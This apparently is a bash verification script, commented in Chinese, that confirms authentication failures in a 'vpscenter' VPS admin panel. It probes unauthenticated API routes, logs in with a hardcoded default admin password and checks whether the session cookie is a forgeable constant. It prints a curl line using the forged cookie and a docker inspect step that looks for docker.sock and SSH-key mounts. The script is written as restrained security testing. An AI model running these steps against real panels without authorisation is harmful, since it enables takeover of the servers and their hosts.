#!/usr/bin/env bash
# vpscenter 管理面认证失效验证（固定常量 Cookie / 硬编码口令 / 全 API 未鉴权）
#
# 前置：
#   - 能访问 vpscenter 的 3001（常见为容器 vpscenter-app 映射；若只 bind 127.0.0.1，
#     需先在本机或同网段执行）
#   - VPS_PASS 为源码 ADMIN_PASS 的默认值（app.py: ADMIN_PASS = os.getenv("VPSCENTER_PASS", "<默认值>")）
# 原则：除 1 发登录外全走 GET；不要调用容器启停动作，不要开终端。
#
# 用法：BASE=http://127.0.0.1:3001 VPS_PASS='<默认口令>' bash vpscenter-auth-bypass-check.sh

set -u
BASE="${BASE:-http://127.0.0.1:3001}"
VPS_PASS="${VPS_PASS:-}"
JAR1=$(mktemp); JAR2=$(mktemp)

say(){ printf '\n=== %s ===\n' "$*"; }

# ---------------------------------------------------------------------------
say "1) 基线：未登录访问页面应被 check_login 拦下（期望 302 -> /login）"
# 若这里直接 200，说明连页面也没鉴权，问题更严重。
curl -s -o /dev/null -D - "$BASE/" | sed -n '1p;/^[Ll]ocation:/p'

# ---------------------------------------------------------------------------
say "2) 核心判据：零 Cookie 打业务 API（期望 401/403；实测 200 即未鉴权）"
# 200 且 body 含 "success":true / "nodes" 且能列出多台 VPS 的 ip/role/metrics ⇒ 全部 /api/* 未挂鉴权
curl -s -D - "$BASE/api/fleet/metrics" | head -c 4000

say "2b) 同类未鉴权面：容器日志 / 容器动作 / 终端（只探存在性）"
# 只读探：日志接口。不带参数时也常回 200/422，二者都说明路由可达且无 401。
curl -s -o /dev/null -w 'GET /api/container/logs -> %{http_code}\n' "$BASE/api/container/logs"
# 不要真发 action；仅看无 Cookie 时是否返回鉴权类错误：
curl -s -o /dev/null -w 'GET /api/container/action(探测) -> %{http_code}\n' "$BASE/api/container/action"
# WebSocket 终端握手（有 websocat 时）：
#   websocat -v "ws://<host>:3001/ws/terminal"   # 无 401/403 即未鉴权
# 无 websocat 时可用 python websockets 库手搓握手，判据同：不被 401/403 拒绝。

# ---------------------------------------------------------------------------
say "3) 管理员口令是否为硬编码默认值（期望 200 success=true）"
if [ -z "$VPS_PASS" ]; then
  echo "skip: 未提供 VPS_PASS（可从源码 app.py 的 ADMIN_PASS 默认值 / 部署 env 取）"
else
  curl -s -c "$JAR1" -D - -X POST "$BASE/api/auth/login" \
    -H 'Content-Type: application/json' \
    --data "{\"username\":\"admin\",\"password\":\"$VPS_PASS\"}" | head -c 3000
fi

# ---------------------------------------------------------------------------
say "4) 会话 Cookie 是否恒定（恒定 = 无随机/无 MAC = 可离线伪造）"
# 同一口令登录两次，比较两次下发的 cookie 值。相同即证明登录态只是个固定常量。
if [ -n "$VPS_PASS" ]; then
  curl -s -c "$JAR2" -o /dev/null -X POST "$BASE/api/auth/login" \
    -H 'Content-Type: application/json' \
    --data "{\"username\":\"admin\",\"password\":\"$VPS_PASS\"}"
  V1=$(awk '/vpscenter_auth/{print $7}' "$JAR1" | tail -1)
  V2=$(awk '/vpscenter_auth/{print $7}' "$JAR2" | tail -1)
  echo "login#1 cookie = ${V1:0:6}...(len=${#V1})"
  echo "login#2 cookie = ${V2:0:6}...(len=${#V2})"
  if [ -n "$V1" ] && [ "$V1" = "$V2" ]; then
    echo "[+] 两次登录 Cookie 完全相同 -> 固定常量会话，可手写伪造"
    echo "    验证伪造：curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' \\"
    echo "               -H 'Cookie: vpscenter_auth=$V1' $BASE/"
    echo "    期望 200 且 size 与已登录仪表盘一致（典型 39877）；无 Cookie 时 302。"
  else
    echo "[-] 两次不一致 -> 存在随机/签名，本结论不成立，别继续投入"
  fi
fi

# ---------------------------------------------------------------------------
say "5) 源码级确证（能落到宿主/容器文件系统时）"
cat <<'EOF'
# 在目标主机执行：
grep -nE 'ADMIN_PASS|check_login|vpscenter_auth' /home/ubuntu/vpscenter/app.py
# 判据三项全中才算实锤：
#   a) ADMIN_PASS = os.getenv("VPSCENTER_PASS", "<字面量默认口令>")
#   b) def check_login(...): ... return val == "<字面量常量>"
#   c) grep -c check_login 只有 2 处调用（/login 与 /），其余路由无依赖注入
# 容器挂载面：
docker inspect <容器名> --format '{{json .Mounts}}'
# 命中 /var/run/docker.sock 与 ~/.ssh -> 未鉴权的容器动作/终端 = 宿主控制 + 宿主 SSH 私钥
EOF

echo
echo "清理: rm -f '$JAR1' '$JAR2'"